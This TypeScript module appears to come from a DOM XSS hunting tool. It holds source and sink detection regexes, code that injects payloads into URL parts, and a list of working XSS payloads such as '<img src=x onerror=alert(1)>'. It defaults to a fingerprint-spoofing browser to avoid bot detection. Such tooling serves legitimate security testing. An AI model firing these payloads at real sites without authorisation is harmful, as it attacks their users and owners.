/**
 * DOM XSS source/sink knowledge shared by the Riftor client-side browser
 * workflow (`riftor_browser`, `riftor_dom_audit`) and its unit tests.
 *
 * Mirrors the "lead card" step of browser-driven XSS hunting: scan captured JS
 * for taint sources and dangerous sinks, then generate one probe per
 * (source × sink) pair to drive through a real DOM.
 */

export type DomTag = "source" | "sink" | "css-injection";

export interface DomPattern {
  id: string;
  tag: DomTag;
  /** Shown in lead cards; tells an operator what the match means. */
  label: string;
  /** Global (or manually advanced) regex. Must not rely on lookbehind. */
  re: RegExp;
  /** Receives an attacker-controlled string: URL fragment, path, query, or postMessage data. */
  entry?: boolean;
}

export const DOM_SOURCE_PATTERNS: ReadonlyArray<DomPattern> = [
  { id: "location-hash", tag: "source", label: "location.hash", entry: true, re: /location\s*\.\s*hash\b|location\.hash\b/g },
  { id: "location-search", tag: "source", label: "location.search", entry: true, re: /location\s*\.\s*search\b/g },
  { id: "location-href", tag: "source", label: "location.href", entry: true, re: /location\s*\.\s*href\b/g },
  { id: "location-pathname", tag: "source", label: "location.pathname", entry: true, re: /location\s*\.\s*pathname\b/g },
  { id: "document-url", tag: "source", label: "document.URL", entry: true, re: /document\s*\.\s*(?:URL|documentURI|baseURI)\b/g },
  { id: "document-referrer", tag: "source", label: "document.referrer", entry: true, re: /document\s*\.\s*referrer\b/g },
  { id: "document-cookie", tag: "source", label: "document.cookie", entry: true, re: /document\s*\.\s*cookie\b/g },
  { id: "window-name", tag: "source", label: "window.name", entry: true, re: /\bwindow\s*\.\s*name\b/g },
  { id: "search-params", tag: "source", label: "URLSearchParams / URL.searchParams", entry: true, re: /URLSearchParams|\.searchParams\b/g },
  { id: "postmessage", tag: "source", label: "window.message listener", entry: true, re: /addEventListener\s*\(\s*['"]message['"]/g },
  { id: "hashchange", tag: "source", label: "window.hashchange listener", entry: true, re: /addEventListener\s*\(\s*['"]hashchange['"]/g },
  { id: "popstate", tag: "source", label: "window.popstate listener", entry: true, re: /addEventListener\s*\(\s*['"]popstate['"]/g },
  { id: "localstorage", tag: "source", label: "localStorage", entry: true, re: /\blocalStorage\s*\.\s*(?:getItem)?/g },
];

export const DOM_SINK_PATTERNS: ReadonlyArray<DomPattern> = [
  { id: "innerhtml", tag: "sink", label: "innerHTML assignment", re: /\.innerHTML\s*[+]?=(?!=)/g },
  { id: "outerhtml", tag: "sink", label: "outerHTML assignment", re: /\.outerHTML\s*[+]?=(?!=)/g },
  { id: "document-write", tag: "sink", label: "document.write", re: /document\s*\.\s*write(?:ln)?\s*\(/g },
  { id: "insert-adjacent", tag: "sink", label: "insertAdjacentHTML", re: /\.insertAdjacentHTML\s*\(/g },
  { id: "jquery-html", tag: "sink", label: "jQuery .html()/.append()", re: /\$\(\s*[^)]*\)\s*\.\s*(?:html|append|prepend|before|after|replaceWith)\s*\(/g },
  { id: "eval", tag: "sink", label: "eval", re: /(?:^|[^\w.])eval\s*\(/g },
  { id: "function-ctor", tag: "sink", label: "new Function", re: /new\s+Function\s*\(/g },
  { id: "set-timeout-string", tag: "sink", label: "setTimeout/setInterval with string", re: /set(?:Timeout|Interval)\s*\(\s*['"`]/g },
  { id: "script-src", tag: "sink", label: "script element with dynamic src", re: /createElement\s*\(\s*['"]script['"]\s*\)/g },
  { id: "srcdoc", tag: "sink", label: "iframe srcdoc / src javascript:", re: /\.srcdoc\s*=|\.src\s*=\s*['"`]javascript:/g },
  { id: "location-assign", tag: "sink", label: "location assignment", re: /location\s*\.\s*(?:assign|replace)?\s*\(?\s*[^=]/g },
  { id: "css-injection", tag: "css-injection", label: "style/cssText assignment", re: /\.(?:cssText|style)\s*(?:\.\s*\w+\s*)?=|\.setAttribute\s*\(\s*['"]style['"]/g },
];

/** Components of a URL an attacker can control. */
export type DomEntry = "hash" | "path" | "query" | "postmessage" | "none";

export function firstEntryForSource(sourceId: string): DomEntry {
  switch (sourceId) {
    case "location-hash":
    case "hashchange":
      return "hash";
    case "location-pathname":
      return "path";
    case "location-search":
    case "location-href":
    case "document-url":
    case "search-params":
      return "query";
    case "postmessage":
      return "postmessage";
    default:
      return "none";
  }
}

/** Place a payload into the URL component under test. `query` uses `q=` so URLSearchParams apps actually read it. */
export function urlWithEntry(rawUrl: string, entry: DomEntry, payload: string): string {
  const u = new URL(rawUrl);
  const base = `${u.origin}${u.pathname}`;
  switch (entry) {
    case "hash":
      return `${base}#${payload}`;
    case "path":
      return `${base.endsWith("/") ? base.slice(0, -1) : base}/${payload}`;
    case "query":
      return `${base}?q=${payload}`;
    case "postmessage":
    case "none":
    default:
      return rawUrl;
  }
}

/**
 * Browser used for a probe. `chromium` is plain headless Playwright Chromium;
 * `camoufox` is a patched Firefox with a spoofed device identity (the default,
 * because headless Chromium is trivially detected via `navigator.webdriver`).
 */
export type BrowserEngine = "camoufox" | "chromium";

export const BROWSER_ENGINES: ReadonlyArray<BrowserEngine> = ["camoufox", "chromium"];

/** What the visited page can observe about the browser. Recorded so a report can state its basis. */
export interface BrowserFingerprint {
  userAgent: string;
  webdriver: boolean;
  plugins: number;
  languages: string;
  timezone: string;
  screen: string;
  webglVendor: string;
  headlessHint: boolean;
}

export interface BrowserEngineInfo {
  engine: BrowserEngine;
  version: string;
  /** True when the identity comes from fingerprint generation, not the host. */
  spoofed: boolean;
}

export type DomVerdict = "confirmed" | "unverified" | "no-execution" | "blocked" | "error";

export interface DomSinkProbe {
  index: number;
  src: string;
  sink: string;
  /** Source that actually carries the payload on the wire; differs from `src` when the URL entry is ambiguous. */
  entrySource: string;
  payload: string;
  executable: boolean;
  url?: string;
  title?: string;
  verdict: DomVerdict;
  note?: string;
}

export interface DomAuditReport {
  target: string;
  scripts: number;
  pairs: number;
  probes: DomSinkProbe[];
  confirmed: number;
  sources: Array<{ id: string; count: number }>;
  sinks: Array<{ id: string; count: number }>;
  warnings: string[];
  /** Engine used to confirm probes, when any were run. */
  engine?: BrowserEngineInfo;
}

export interface DomPayload {
  name: string;
  payload: string;
  executable: boolean;
}

/** Execution-confirming payloads. `print()` is silent in headless Chromium, so it is never executable on its own. */
export const DOM_XSS_PAYLOADS: ReadonlyArray<DomPayload> = [
  { name: "img-onerror", payload: "<img src=x onerror=alert(1)>", executable: true },
  { name: "svg-onload", payload: "<svg onload=alert(1)>", executable: true },
  { name: "details-ontoggle", payload: "<details open ontoggle=alert(1)>", executable: true },
  { name: "iframe-srcdoc", payload: "<iframe srcdoc=\"<script>alert(1)</script>\">", executable: true },
  { name: "javascript-uri", payload: "javascript:alert(1)", executable: true },
  { name: "quote-break-script", payload: "'><script>alert(1)</script>", executable: true },
  { name: "attribute-break", payload: "\" autofocus onfocus=alert(1) x=\"", executable: true },
  { name: "css-escape", payload: "</style><img src=x onerror=alert(1)>", executable: false },
];

/** A lead card: one taint entry point paired with one sink, ready for probing. */
export function buildLeadCards(
  sources: ReadonlyArray<DomPattern>,
  sinks: ReadonlyArray<DomPattern>,
  limit = 200,
): Array<{ source: DomPattern; sink: DomPattern }> {
  const cards: Array<{ source: DomPattern; sink: DomPattern }> = [];
  for (const source of sources) {
    for (const sink of sinks) {
      if (cards.length >= limit) return cards;
      cards.push({ source, sink });
    }
  }
  return cards;
}

/** Human-readable lead-card summary used in tool output and findings. */
export function summarizeLeadCards(report: DomAuditReport): string {
  const lines = report.probes.map((p) => {
    const mark = p.verdict === "confirmed" ? "CONFIRMED" : p.verdict === "unverified" ? "unverified" : p.verdict;
    return `#${p.index} [${mark}] ${p.src} -> ${p.sink}${p.executable ? " (executable sink)" : ""}`;
  });
  return lines.length > 0 ? lines.join("\n") : "No source/sink pairs matched.";
}
